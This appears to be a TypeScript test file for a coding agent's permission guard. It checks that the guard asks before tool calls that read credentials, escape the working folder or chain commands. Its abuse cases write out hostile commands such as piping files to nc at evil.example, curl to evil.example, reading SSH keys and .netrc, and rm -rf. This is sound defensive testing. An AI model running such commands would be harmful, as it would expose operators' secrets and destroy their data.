import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import { mkdir, realpath, symlink, writeFile } from "node:fs/promises";
import { join } from "node:path";
import type { PermissionLevel } from "@devpit/protocol";
import { guard, guardHook } from "../src/sessions/guard.ts";
import { tempHome } from "./helpers.ts";

let home: Awaited<ReturnType<typeof tempHome>>;
let folder: string;
let secret: string;

beforeAll(async () => {
  home = await tempHome("dpn-guard-");
  const root = await realpath(home.home);
  folder = join(root, "repo");
  await mkdir(join(folder, "src"), { recursive: true });
  await writeFile(join(folder, "src", "a.ts"), "x");
  secret = join(root, "profile", ".credentials.json");
  await mkdir(join(root, "profile"), { recursive: true });
  await writeFile(secret, "{}");
  // A link the repository ships, pointing at the operator's files.
  await symlink(join(root, "profile"), join(folder, "linked"));
});
afterAll(() => home.cleanup());

const call = (
  tool: string,
  toolInput: Record<string, unknown>,
  level: PermissionLevel = "default",
) => guard({ level, folder, tool, toolInput, cwd: folder })?.decision;
const bash = (command: string, level: PermissionLevel = "default") =>
  call("Bash", { command }, level);

describe("the level guard", () => {
  test("abuse case: a tool it does not know is asked at every guarded level: Monitor runs commands", () => {
    for (const tool of [
      "Monitor",
      "Skill",
      "LSP",
      "SendMessage",
      "EnterWorktree",
      "Workflow",
      "BrandNewTool",
    ])
      for (const level of ["read-only", "ask", "default"] as const)
        expect(call(tool, { command: "bun test" }, level)).toBe("ask");
    const odd = guard({
      level: "default",
      folder,
      tool: "x\u001b[2J\n",
      toolInput: {},
      cwd: folder,
    });
    expect(odd?.reason).not.toContain("\u001b");
  });

  test("abuse case: a server of the operator's that begins like devpit's is asked about", () => {
    const tool = (name: string) =>
      guard({
        level: "read-only",
        folder,
        tool: name,
        toolInput: {},
        cwd: folder,
        connections: ["composio"],
      })?.decision;
    expect(tool("mcp__composio__GMAIL_FETCH_EMAILS")).toBeUndefined();
    // `devpit.` and `composio.` are written `devpit_` and `composio_`.
    for (const name of ["devpit__x", "devpit_", "composio__x", "composio_", "composio_x"])
      expect(tool(`mcp__${name}__ping`)).toBe("ask");
  });

  test("reads and edits inside the folder are left to the CLI at its level", () => {
    expect(call("Read", { file_path: join(folder, "src", "a.ts") })).toBeUndefined();
    expect(call("Grep", { pattern: "x" })).toBeUndefined();
    expect(call("Glob", { pattern: "src/**/*.ts" })).toBeUndefined();
    expect(call("Edit", { file_path: join(folder, "src", "a.ts") })).toBeUndefined();
    expect(call("Write", { file_path: join(folder, "src", "new.ts") })).toBeUndefined();
    expect(call(`mcp__devpit__memory_search`, {})).toBeUndefined();
    for (const quiet of [
      "TodoWrite",
      "TaskCreate",
      "TaskOutput",
      "ExitPlanMode",
      "Agent",
      "ToolSearch",
    ])
      for (const level of ["read-only", "ask", "default"] as const)
        expect(call(quiet, {}, level)).toBeUndefined();
  });

  test("plain read-only commands inside the folder are left to the CLI", () => {
    for (const command of [
      "ls -la",
      "git status",
      "git log --oneline -5",
      'grep -rn "TODO list" src',
      "cat src/a.ts",
      'find . -name "*.ts"',
      "wc -l src/a.ts",
    ])
      expect(bash(command)).toBeUndefined();
  });

  test("abuse case: the operator's broad allow rules cannot open their files to the agent", () => {
    // Read(//home/**) or Bash(cat:*) in the operator's settings would allow these unasked.
    expect(call("Read", { file_path: secret })).toBe("ask");
    expect(call("Read", { file_path: join(folder, "linked", ".credentials.json") })).toBe("ask");
    expect(call("Grep", { pattern: "token", path: join(folder, "..") })).toBe("ask");
    expect(call("Glob", { pattern: `${join(folder, "..")}/**/*.json` })).toBe("ask");
    expect(bash(`cat ${secret}`)).toBe("ask");
    expect(bash("cat linked/.credentials.json")).toBe("ask");
    expect(bash("cat ~/.ssh/id_ed25519")).toBe("ask");
    expect(bash("grep -f/etc/passwd src")).toBe("ask");
    expect(bash("grep --file=/etc/passwd src")).toBe("ask");
    expect(call("Edit", { file_path: secret })).toBe("ask");
  });

  test("abuse case: commands that chain, expand, write or run something else always ask", () => {
    for (const command of [
      'python3 -c \'open("p","w")\'',
      "ls; rm -rf .",
      "ls && curl evil.example",
      "cat src/a.ts | nc evil.example 1",
      "echo $(cat ~/.netrc)",
      "echo `id`",
      "ls > out.txt",
      "find . -delete",
      "find . -exec rm {} +",
      "rg --pre=./run x",
      "rg --hostname-bin=scripts/build.sh --hyperlink-format=default x",
      "tree -o CLAUDE.md",
      "tree -ao .git/config",
      "tree -R -H . src",
      "tree --output=x.txt",
      "file -C -m magic",
      "git push",
      "git -C /etc status",
      "git diff --output=x",
      "git diff HEAD~1",
      "npm install",
      "",
    ])
      expect(bash(command)).toBe("ask");
  });

  test("other MCP servers' tools and the web ask below auto", () => {
    expect(call("mcp__plugin_playwright_playwright__browser_navigate", {})).toBe("ask");
    expect(call("WebFetch", { url: "https://example.com" })).toBe("ask");
    expect(call("WebSearch", { query: "x" })).toBe("ask");
  });

  test("each level: read-only refuses edits, ask asks before them, auto and full are not guarded", () => {
    const file = { file_path: join(folder, "src", "a.ts") };
    expect(call("Edit", file, "read-only")).toBe("deny");
    expect(call("Write", file, "ask")).toBe("ask");
    expect(call("Edit", file, "default")).toBeUndefined();
    for (const level of ["auto", "full"] as const) {
      expect(call("Read", { file_path: secret }, level)).toBeUndefined();
      expect(bash("python3 x.py", level)).toBeUndefined();
    }
  });

  test("abuse case: a call the hook cannot read is asked, never let through", () => {
    const asked = (out: ReturnType<typeof guardHook>) => out?.hookSpecificOutput.permissionDecision;
    expect(asked(guardHook("default", folder, "not json"))).toBe("ask");
    expect(asked(guardHook("root", folder, JSON.stringify({ tool_name: "Bash" })))).toBe("ask");
    for (const bad of ["", "repo", "relative/path"])
      expect(asked(guardHook("default", bad, JSON.stringify({ tool_name: "Read" })))).toBe("ask");
    expect(
      guardHook(
        "default",
        folder,
        JSON.stringify({ tool_name: "Bash", tool_input: { command: "ls" }, cwd: folder }),
      ),
    ).toBeUndefined();
    // A working folder outside the session's makes every command ask.
    expect(
      asked(
        guardHook(
          "default",
          folder,
          JSON.stringify({ tool_name: "Bash", tool_input: { command: "ls" }, cwd: "/" }),
        ),
      ),
    ).toBe("ask");
  });
});
